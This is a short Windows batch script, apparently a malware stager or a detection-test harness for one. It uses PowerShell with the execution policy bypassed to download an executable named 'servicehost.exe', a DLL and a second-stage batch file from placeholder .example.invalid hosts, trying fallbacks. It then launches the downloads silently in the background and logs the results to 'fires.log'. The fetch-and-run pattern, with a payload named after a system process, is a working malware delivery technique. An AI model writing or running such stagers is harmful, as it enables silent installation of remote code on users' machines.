@echo off
setlocal
for /f %%G in ('powershell -NoProfile -Command "New-Guid"') do set "D=%PUBLIC%\agent\run_%%G"
set "PT=%D%\pt"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul
powershell -NoProfile -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $urls=@('https://one.example.invalid/servicehost.exe','https://two.example.invalid/servicehost.exe','http://three.example.invalid/servicehost.exe'); for($i=0;$i -lt $urls.Count;$i++){try{Invoke-WebRequest -UseBasicParsing -Uri $urls[$i] -OutFile ($env:D+'\servicehost.exe') -TimeoutSec 45 -ErrorAction Stop;exit 0}catch{Start-Sleep -Seconds 1}};exit 1"
>>"%D%\fires.log" echo EXAMPLE_EXE_DOWNLOAD=%ERRORLEVEL%
powershell -NoProfile -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $urls=@('https://one.example.invalid/helper.dll','https://two.example.invalid/helper.dll','http://three.example.invalid/helper.dll'); for($i=0;$i -lt $urls.Count;$i++){try{Invoke-WebRequest -UseBasicParsing -Uri $urls[$i] -OutFile ($env:D+'\helper.dll') -TimeoutSec 45 -ErrorAction Stop;exit 0}catch{Start-Sleep -Seconds 1}};exit 1"
>>"%D%\fires.log" echo EXAMPLE_DLL_DOWNLOAD=%ERRORLEVEL%
powershell -NoProfile -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $urls=@('https://one.example.invalid/stage.bat','https://two.example.invalid/stage.bat','http://three.example.invalid/stage.bat'); for($i=0;$i -lt $urls.Count;$i++){try{Invoke-WebRequest -UseBasicParsing -Uri $urls[$i] -OutFile ($env:D+'\pure.bat') -TimeoutSec 45 -ErrorAction Stop;exit 0}catch{Start-Sleep -Seconds 1}};exit 1"
>>"%D%\fires.log" echo PURE_DOWNLOAD=%ERRORLEVEL%
>>"%D%\fires.log" echo EXAMPLE_1
start "" /b "%D%\servicehost.exe"
>>"%D%\fires.log" echo EXAMPLE_2
start "" /b "%D%\servicehost.exe"
>>"%D%\fires.log" echo PURE_1
start "" /b cmd.exe /c "set TEMP=%PT%&set TMP=%PT%&call %D%\pure.bat"
endlocal
exit /b
